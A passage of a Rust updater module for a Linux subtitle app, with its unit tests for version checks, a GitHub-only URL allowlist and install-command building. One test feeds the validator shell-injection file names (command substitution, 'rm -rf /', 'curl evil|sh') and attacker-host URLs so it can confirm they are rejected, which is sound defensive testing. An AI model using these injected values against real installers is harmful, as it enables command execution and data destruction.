    let mut downloaded: u64 = 0;
    let mut last_emit: Option<Instant> = None;
    let st_chunk = Arc::clone(st);
    let info_chunk = info.clone();
    let cur_ver_chunk = cur_ver.clone();
    let st_finish = Arc::clone(st);
    let info_finish = info.clone();
    let cur_ver_finish = cur_ver.clone();

    let res = pending
        .download_and_install(
            move |chunk_len, content_len| {
                downloaded = downloaded.saturating_add(chunk_len as u64);
                let now_inst = Instant::now();
                let is_complete = content_len.is_some_and(|t| downloaded >= t);
                if is_complete || last_emit.is_none_or(|t| now_inst.duration_since(t) >= PROGRESS_EMIT_INTERVAL) {
                    last_emit = Some(now_inst);
                    st_chunk.updater.set_and_emit(
                        &st_chunk.app,
                        UpdateState::Downloading {
                            current_version: cur_ver_chunk.clone(),
                            mode,
                            package_kind,
                            update: info_chunk.clone(),
                            downloaded,
                            total: content_len,
                        },
                    );
                }
            },
            move || {
                st_finish.updater.set_and_emit(
                    &st_finish.app,
                    UpdateState::Installing {
                        current_version: cur_ver_finish,
                        mode,
                        package_kind,
                        update: info_finish,
                    },
                );
            },
        )
        .await;

    match res {
        Ok(()) => {
            crate::logs::log("app", &format!("updater: installed v{}, restarting", info.version));
            st.card_jobs.shutdown();
            let _ = tokio::time::timeout(Duration::from_secs(3), st.sessions.close()).await;
            st.app.restart();
        }
        Err(e) => {
            crate::logs::log("app", &format!("updater install failed: {e}"));
            let message = format_updater_error(&e);
            st.updater.set_pending(Some((info.clone(), pending)));
            st.updater.set_and_emit(
                &st.app,
                UpdateState::Error {
                    current_version: cur_ver,
                    mode,
                    package_kind,
                    message: message.clone(),
                    update: Some(info),
                    checked_at: now(),
                },
            );
            Err(message)
        }
    }
}

/// Persists `updates.skippedVersion` (or clears it when empty) and updates the cached state.
pub async fn skip(st: &Arc<AppState>, version: String) -> Result<UpdateState, String> {
    let norm = normalize_version(&version);
    crate::setup::validate_skipped_version(&norm)?;
    {
        let _guard = st.config_lock.lock().await;
        let mut next_cfg = (*st.cfg()).clone();
        next_cfg.updates.skipped_version = norm.clone();
        let _ = crate::setup::apply_locked(st, next_cfg, crate::setup::By::App, true).await?;
    }
    sync_skipped(st, &norm);
    Ok(st.updater.current_state())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn semver_comparison_and_normalization() {
        assert_eq!(normalize_version(" v0.6.0 "), "0.6.0");
        assert_eq!(normalize_version("V1.2.3-rc.1"), "1.2.3-rc.1");
        assert_eq!(normalize_version("0.5.3"), "0.5.3");

        assert!(is_newer_version("0.5.3", "0.5.4").unwrap());
        assert!(is_newer_version("0.5.3", "v0.6.0").unwrap());
        assert!(is_newer_version("0.5.3", "1.0.0").unwrap());
        assert!(is_newer_version("0.5.3-rc.1", "0.5.3").unwrap());
        assert!(is_newer_version("0.5.3", "0.6.0-beta.1").unwrap());

        assert!(!is_newer_version("0.5.3", "0.5.3").unwrap());
        assert!(!is_newer_version("0.5.3", "v0.5.3").unwrap());
        assert!(!is_newer_version("0.5.3", "0.5.2").unwrap());
        assert!(!is_newer_version("0.5.3", "0.5.3-rc.1").unwrap());

        assert!(is_newer_version("0.5.3", "not-semver").is_err());
        assert!(is_newer_version("0.5.3", "0.6").is_err());
    }

    #[test]
    fn parses_latest_json_manifest() {
        let raw = br#"{
            "version": "0.6.0",
            "notes": "Bug fixes and improvements",
            "pub_date": "2026-12-08T10:00:00Z",
            "platforms": {
                "linux-x86_64": { "url": "https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle.AppImage", "signature": "sig" }
            }
        }"#;
        let m = parse_latest_manifest(raw).unwrap();
        assert_eq!(m.version, "0.6.0");
        assert_eq!(m.notes.as_deref(), Some("Bug fixes and improvements"));
        assert_eq!(m.pub_date.as_deref(), Some("2026-12-08T10:00:00Z"));

        // Minimal manifest without optional fields still parses.
        let minimal = parse_latest_manifest(br#"{"version":"v0.6.1"}"#).unwrap();
        assert_eq!(normalize_version(&minimal.version), "0.6.1");
        assert_eq!(minimal.notes, None);
        assert_eq!(minimal.pub_date, None);

        // Invalid semver in manifest is rejected.
        assert!(parse_latest_manifest(br#"{"version":"latest"}"#).is_err());
        assert!(parse_latest_manifest(br#"{"notes":"no version"}"#).is_err());
    }

    #[test]
    fn parses_os_release_for_supported_distros() {
        assert_eq!(
            parse_os_release_package_kind("NAME=\"Fedora Linux\"\nID=fedora\nVERSION_ID=42\n"),
            LinuxPackageKind::Rpm
        );
        assert_eq!(
            parse_os_release_package_kind("ID=\"rocky\"\nID_LIKE=\"rhel centos fedora\"\n"),
            LinuxPackageKind::Rpm
        );
        assert_eq!(
            parse_os_release_package_kind("ID=\"opensuse-tumbleweed\"\nID_LIKE=\"opensuse suse\"\n"),
            LinuxPackageKind::Rpm
        );
        assert_eq!(
            parse_os_release_package_kind("ID=debian\nVERSION_ID=\"12\"\n"),
            LinuxPackageKind::Deb
        );
        assert_eq!(
            parse_os_release_package_kind("ID=ubuntu\nID_LIKE=debian\n"),
            LinuxPackageKind::Deb
        );
        assert_eq!(
            parse_os_release_package_kind("ID=linuxmint\nID_LIKE=\"ubuntu debian\"\n"),
            LinuxPackageKind::Deb
        );
        assert_eq!(
            parse_os_release_package_kind("ID=pop\nID_LIKE=\"ubuntu debian\"\n"),
            LinuxPackageKind::Deb
        );
        assert_eq!(
            parse_os_release_package_kind("ID=arch\n"),
            LinuxPackageKind::Arch
        );
        assert_eq!(
            parse_os_release_package_kind("ID=manjaro\nID_LIKE=arch\n"),
            LinuxPackageKind::Arch
        );
        assert_eq!(
            parse_os_release_package_kind("ID=endeavouros\nID_LIKE='arch'\n"),
            LinuxPackageKind::Arch
        );
        assert_eq!(
            parse_os_release_package_kind("ID=cachyos\nID_LIKE=arch\n"),
            LinuxPackageKind::Arch
        );
        assert_eq!(
            parse_os_release_package_kind("ID=nixos\n"),
            LinuxPackageKind::Unknown
        );
        assert_eq!(parse_os_release_package_kind("# comment only\n"), LinuxPackageKind::Unknown);
    }

    #[test]
    fn detects_dev_build_executable_paths() {
        assert!(is_dev_build_exe(Path::new("/home/user/smart-subtitle/src-tauri/target/debug/smart-subtitle")));
        assert!(is_dev_build_exe(Path::new("/home/user/smart-subtitle/src-tauri/target/release/smart-subtitle")));
        assert!(is_dev_build_exe(Path::new(
            "/home/user/smart-subtitle/src-tauri/target/x86_64-unknown-linux-gnu/release/smart-subtitle"
        )));
        assert!(!is_dev_build_exe(Path::new("/usr/bin/smart-subtitle")));
        assert!(!is_dev_build_exe(Path::new("/usr/local/bin/smart-subtitle")));
    }

    #[test]
    fn redirect_host_allowlist_permits_only_github_https() {
        for ok in [
            "https://github.com/Tomato1337/smart-subtitles/releases/latest/download/latest.json",
            "https://api.github.com/repos/Tomato1337/smart-subtitles/releases/tags/v0.6.0",
            "https://objects.githubusercontent.com/github-production-release-asset-2e65be/12345",
            "https://release-assets.githubusercontent.com/file.json",
            "https://GITHUB.COM/Tomato1337/smart-subtitles",
            "https://github.com:443/Tomato1337/smart-subtitles",
        ] {
            let u = url::Url::parse(ok).unwrap();
            assert!(is_allowed_github_url(&u), "expected {ok} to be allowed");
        }

        for bad in [
            "http://github.com/Tomato1337/smart-subtitles/releases/latest/download/latest.json",
            "http://objects.githubusercontent.com/file",
            "https://evil.example/latest.json",
            "https://github.com.evil.example/latest.json",
            "https://evilgithub.com/latest.json",
            "https://githubusercontent.com/file",
            "https://evilgithubusercontent.com/file",
            "https://user:pass@github.com/Tomato1337/smart-subtitles",
            "https://github.com:8443/Tomato1337/smart-subtitles",
            "https://127.0.0.1/latest.json",
        ] {
            let u = url::Url::parse(bad).unwrap();
            assert!(!is_allowed_github_url(&u), "expected {bad} to be rejected");
        }
    }

    #[test]
    fn generates_package_urls_and_commands_from_assets_and_fallbacks() {
        let assets = vec![
            GithubReleaseAsset {
                name: "smart-subtitle-0.6.0-1.x86_64.rpm".into(),
                browser_download_url:
                    "https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle-0.6.0-1.x86_64.rpm"
                        .into(),
            },
            GithubReleaseAsset {
                name: "smart-subtitle_0.6.0_amd64.deb".into(),
                browser_download_url:
                    "https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle_0.6.0_amd64.deb"
                        .into(),
            },
            GithubReleaseAsset {
                name: "smart-subtitle-bin-0.6.0-1-x86_64.pkg.tar.zst".into(),
                browser_download_url:
                    "https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle-bin-0.6.0-1-x86_64.pkg.tar.zst"
                        .into(),
            },
        ];

        let (url, cmd) = resolve_package_download(LinuxPackageKind::Rpm, "0.6.0", &assets);
        assert_eq!(url.as_deref(), Some(assets[0].browser_download_url.as_str()));
        assert_eq!(
            cmd.as_deref(),
            Some("curl -fLO 'https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle-0.6.0-1.x86_64.rpm' && sudo dnf install './smart-subtitle-0.6.0-1.x86_64.rpm'")
        );

        let (url, cmd) = resolve_package_download(LinuxPackageKind::Deb, "0.6.0", &assets);
        assert_eq!(url.as_deref(), Some(assets[1].browser_download_url.as_str()));
        assert_eq!(
            cmd.as_deref(),
            Some("curl -fLO 'https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle_0.6.0_amd64.deb' && sudo apt install './smart-subtitle_0.6.0_amd64.deb'")
        );

        let (url, cmd) = resolve_package_download(LinuxPackageKind::Arch, "0.6.0", &assets);
        assert_eq!(url.as_deref(), Some(assets[2].browser_download_url.as_str()));
        assert_eq!(
            cmd.as_deref(),
            Some("curl -fLO 'https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle-bin-0.6.0-1-x86_64.pkg.tar.zst' && sudo pacman -U './smart-subtitle-bin-0.6.0-1-x86_64.pkg.tar.zst'")
        );

        // Fallback when GitHub Release API returned no assets (e.g. rate-limited).
        let (url, cmd) = resolve_package_download(LinuxPackageKind::Rpm, "0.7.0", &[]);
        assert_eq!(
            url.as_deref(),
            Some("https://github.com/Tomato1337/smart-subtitles/releases/download/v0.7.0/smart-subtitle-0.7.0-1.x86_64.rpm")
        );
        assert!(cmd.unwrap().contains("sudo dnf install './smart-subtitle-0.7.0-1.x86_64.rpm'"));

        let (url, cmd) = resolve_package_download(LinuxPackageKind::Deb, "0.7.0", &[]);
        assert_eq!(
            url.as_deref(),
            Some("https://github.com/Tomato1337/smart-subtitles/releases/download/v0.7.0/smart-subtitle_0.7.0_amd64.deb")
        );
        assert!(cmd.unwrap().contains("sudo apt install './smart-subtitle_0.7.0_amd64.deb'"));

        let (url, cmd) = resolve_package_download(LinuxPackageKind::Arch, "0.7.0", &[]);
        assert_eq!(
            url.as_deref(),
            Some("https://github.com/Tomato1337/smart-subtitles/releases/download/v0.7.0/smart-subtitle-bin-0.7.0-1-x86_64.pkg.tar.zst")
        );
        assert!(cmd.unwrap().contains("sudo pacman -U './smart-subtitle-bin-0.7.0-1-x86_64.pkg.tar.zst'"));

        // Unknown package kind yields no download URL or shell command.
        assert_eq!(resolve_package_download(LinuxPackageKind::Unknown, "0.7.0", &assets), (None, None));
    }

    #[test]
    fn rejects_shell_injection_and_untrusted_package_urls() {
        let base = "https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/";
        let bad_cases = [
            ("smart'$(id).rpm", format!("{base}smart'$(id).rpm")),
            ("smart;rm -rf /.rpm", format!("{base}smart;rm -rf /.rpm")),
            ("../evil.rpm", format!("{base}../evil.rpm")),
            ("-flag.rpm", format!("{base}-flag.rpm")),
            ("smart.rpm.sig", format!("{base}smart.rpm.sig")),
            ("smart.src.rpm", format!("{base}smart.src.rpm")),
            (
                "smart.rpm",
                "https://evil.example/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart.rpm".into(),
            ),
            (
                "smart.rpm",
                "http://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart.rpm".into(),
            ),
            ("smart.rpm", format!("{base}smart.rpm?x=';id")),
            ("smart.rpm", format!("{base}other.rpm")),
        ];
        for (name, url) in &bad_cases {
            assert!(
                validate_download_url(url, name, LinuxPackageKind::Rpm).is_err(),
                "expected ({name:?}, {url:?}) to be rejected"
            );
            assert_eq!(build_install_command(LinuxPackageKind::Rpm, url, name), None);
        }

        // Malicious GitHub API asset is ignored and safely falls back to the deterministic package URL.
        let poisoned = vec![GithubReleaseAsset {
            name: "pkg';curl evil|sh;.rpm".into(),
            browser_download_url: format!("{base}pkg';curl evil|sh;.rpm"),
        }];
        let (url, cmd) = resolve_package_download(LinuxPackageKind::Rpm, "0.6.0", &poisoned);
        assert_eq!(
            url.as_deref(),
            Some("https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/smart-subtitle-0.6.0-1.x86_64.rpm")
        );
        assert!(!cmd.unwrap().contains("evil"));
    }

    #[test]
    fn update_state_serializes_with_exact_ipc_wire_names() {
        let info = UpdateInfo {
            current_version: "0.5.3".into(),
            version: "0.6.0".into(),
            pub_date: Some("2026-12-08T10:00:00Z".into()),
            notes: "Notes".into(),
            release_url: "https://github.com/Tomato1337/smart-subtitles/releases/tag/v0.6.0".into(),
            mode: UpdateMode::ExternalPackage,
            package_kind: Some(LinuxPackageKind::Rpm),
            download_url: Some("https://github.com/Tomato1337/smart-subtitles/releases/download/v0.6.0/a.rpm".into()),
            install_command: Some("curl -fLO 'u' && sudo dnf install './a.rpm'".into()),
            skipped: false,
        };

        let idle = serde_json::to_value(UpdateState::Idle {
            current_version: "0.5.3".into(),
            mode: UpdateMode::SelfUpdate,
            package_kind: None,
        })
        .unwrap();
        assert_eq!(idle["status"], "idle");
        assert_eq!(idle["currentVersion"], "0.5.3");
        assert_eq!(idle["mode"], "selfUpdate");
        assert!(idle["packageKind"].is_null());

        let checking = serde_json::to_value(UpdateState::Checking {
            current_version: "0.5.3".into(),
            mode: UpdateMode::ExternalPackage,
            package_kind: Some(LinuxPackageKind::Deb),
        })
        .unwrap();
        assert_eq!(checking["status"], "checking");
        assert_eq!(checking["mode"], "externalPackage");
        assert_eq!(checking["packageKind"], "deb");

        let up_to_date = serde_json::to_value(UpdateState::UpToDate {
            current_version: "0.5.3".into(),
            mode: UpdateMode::SelfUpdate,
            package_kind: None,
            checked_at: 1700000000,
        })
        .unwrap();
        assert_eq!(up_to_date["status"], "upToDate");
        assert_eq!(up_to_date["checkedAt"], 1700000000);

        let avail = serde_json::to_value(UpdateState::Available {
            current_version: "0.5.3".into(),
            mode: UpdateMode::ExternalPackage,
            package_kind: Some(LinuxPackageKind::Rpm),
            update: info.clone(),
            checked_at: 1700000001,
        })
        .unwrap();
        assert_eq!(avail["status"], "available");
        assert_eq!(avail["checkedAt"], 1700000001);
        assert_eq!(avail["update"]["currentVersion"], "0.5.3");
        assert_eq!(avail["update"]["pubDate"], "2026-12-08T10:00:00Z");
        assert_eq!(avail["update"]["releaseUrl"], info.release_url);
        assert_eq!(avail["update"]["packageKind"], "rpm");
        assert_eq!(avail["update"]["downloadUrl"], info.download_url.clone().unwrap());
        assert_eq!(avail["update"]["installCommand"], info.install_command.clone().unwrap());
        assert_eq!(avail["update"]["skipped"], false);

        let dl = serde_json::to_value(UpdateState::Downloading {
            current_version: "0.5.3".into(),
            mode: UpdateMode::SelfUpdate,
            package_kind: None,
            update: info.clone(),
            downloaded: 512,
            total: Some(1024),
        })
        .unwrap();
        assert_eq!(dl["status"], "downloading");
        assert_eq!(dl["downloaded"], 512);
        assert_eq!(dl["total"], 1024);

        let inst = serde_json::to_value(UpdateState::Installing {
            current_version: "0.5.3".into(),
            mode: UpdateMode::SelfUpdate,
            package_kind: None,
            update: info.clone(),
        })
        .unwrap();
        assert_eq!(inst["status"], "installing");

        let err = serde_json::to_value(UpdateState::Error {
            current_version: "0.5.3".into(),
            mode: UpdateMode::SelfUpdate,
            package_kind: None,
            message: "fail".into(),
            update: Some(info),
            checked_at: 1700000002,
        })
        .unwrap();
        assert_eq!(err["status"], "error");
        assert_eq!(err["message"], "fail");
        assert_eq!(err["checkedAt"], 1700000002);
        assert!(err["update"].is_object());
    }
}
